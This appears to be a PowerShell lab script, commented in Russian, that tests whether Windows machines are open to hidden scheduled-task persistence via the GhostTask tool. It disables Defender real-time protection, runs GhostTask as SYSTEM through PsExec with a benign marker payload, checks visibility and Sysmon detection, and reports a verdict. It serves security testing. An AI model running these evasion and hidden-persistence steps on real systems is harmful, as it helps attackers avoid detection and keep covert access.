# scripts/guest-test.ps1
$ErrorActionPreference = "SilentlyContinue"

# Конфигурация
$GhostBin   = "C:\Windows\Temp\GhostTask.exe"
$PsExecPath = "C:\Sysinternals\PsExec64.exe"
$TaskName   = "GhostProbe_Binary"
$MarkerFile = "C:\ghost_pwned.txt"

# Попытка отключить Defender (требует прав Admin, которые у нас есть)
Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath "C:\Windows\Temp" -ErrorAction SilentlyContinue

# --- Helpers ---
function Get-OSVersion { (Get-WmiObject -Class Win32_OperatingSystem).Caption }

function Write-Result {
    param($Status, $Details)
    $Box = $env:COMPUTERNAME
    $OS = (Get-OSVersion).Trim()
    $Time = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    # Сигнатура для парсера
    Write-Output "CSV_RESULT_START|$Box|$OS|GhostTask_Exe_PoC|$Status|$Details|$Time"
}

# --- 0. Cleanup (на случай остатков от прошлого раза) ---
schtasks /delete /tn $TaskName /f > $null 2>&1
Remove-Item $MarkerFile -Force > $null 2>&1
Stop-Process -Name "GhostTask" -Force > $null 2>&1

# --- 1. Attack Execution ---
# Синтаксис GhostTask: GhostTask.exe localhost add [Name] [Program] [Args] [User] [Schedule] [Time]
# Мы запускаем его через PsExec -s (SYSTEM), чтобы у него точно были права ломать реестр,
# так как обычный админ может получить Access Denied на ветку Tree.

$Command = "cmd.exe"
$ArgsPayload = "/c echo pwned > $MarkerFile"
# Формируем строку аргументов для GhostTask
# Важно экранировать кавычки
$GhostArgs = "localhost add $TaskName $Command `"$ArgsPayload`" SYSTEM daily 12:00"

# Запускаем GhostTask из-под SYSTEM
# -accepteula: чтобы PsExec не висел
# -w: рабочая папка
$Proc = Start-Process -FilePath $PsExecPath `
    -ArgumentList "-accepteula -s -w C:\Windows\Temp $GhostBin $GhostArgs" `
    -PassThru -Wait -WindowStyle Hidden

Start-Sleep -Seconds 5

# --- 2. Verification Logic ---

# A. Проверяем видимость (должна быть НЕВИДИМА или ОШИБКА)
# Если GhostTask отработал успешно, schtasks /query может либо не показать задачу, либо выдать ошибку "ERROR: The data is invalid".
$QueryOutput = schtasks /query /tn $TaskName 2>&1
$IsVisible = ($QueryOutput -match $TaskName -and $QueryOutput -notmatch "ERROR")

# B. Проверяем работоспособность (Payload)
# Пытаемся запустить задачу принудительно, даже если она скрыта (GhostTask позволяет запускать скрытые задачи)
schtasks /run /tn $TaskName > $null 2>&1
Start-Sleep -Seconds 3
$IsExecuted = Test-Path $MarkerFile

# C. Анализ Sysmon (Event 1, 12, 13)
# Ищем запуск самого GhostTask.exe или создание ключей
$SysmonStatus = "Quiet"
try {
    $Evt = Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 100 | 
           Where-Object { $_.Message -like "*GhostTask.exe*" -or $_.Message -like "*$TaskName*" }
    if ($Evt) { $SysmonStatus = "Detected" }
} catch { $SysmonStatus = "NoLog" }


# --- 3. Verdict ---

if ($IsExecuted -and -not $IsVisible) {
    # Файл создан, но задача не видна в списке -> 100% УЯЗВИМ
    Write-Result "VULNERABLE" "GhostTask.exe successfully hid the task, and payload executed. Sysmon: $SysmonStatus"
}
elseif ($IsExecuted -and $IsVisible) {
    # Файл создан, но задача видна -> Эксплойт не сработал как надо (не скрыл), но задача создалась
    Write-Result "NOT_VULNERABLE" "Task created but remains visible (Hiding failed). Sysmon: $SysmonStatus"
}
elseif (-not $IsExecuted) {
    # Файл не создан -> Либо Defender убил, либо ОС не дала создать кривую задачу
    # Проверяем, жив ли бинарник (может Defender удалил его при загрузке?)
    if (-not (Test-Path $GhostBin)) {
         Write-Result "DEFENDER_KILLED" "GhostTask.exe was deleted (likely by AV) before execution."
    } else {
         Write-Result "RESISTANT" "Exploit failed to create functional task. OS likely patched."
    }
}

# --- 4. Final Cleanup ---
# Удаляем задачу (если она есть в реестре, schtasks /delete может не сработать, удаляем ветку реестра)
# PsExec нужен снова, чтобы удалить "битую" ветку
$RegKey = "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\$TaskName"
Start-Process $PsExecPath -ArgumentList "-s reg delete `"$RegKey`" /f" -Wait -WindowStyle Hidden > $null 2>&1
Remove-Item $MarkerFile -Force > $null 2>&1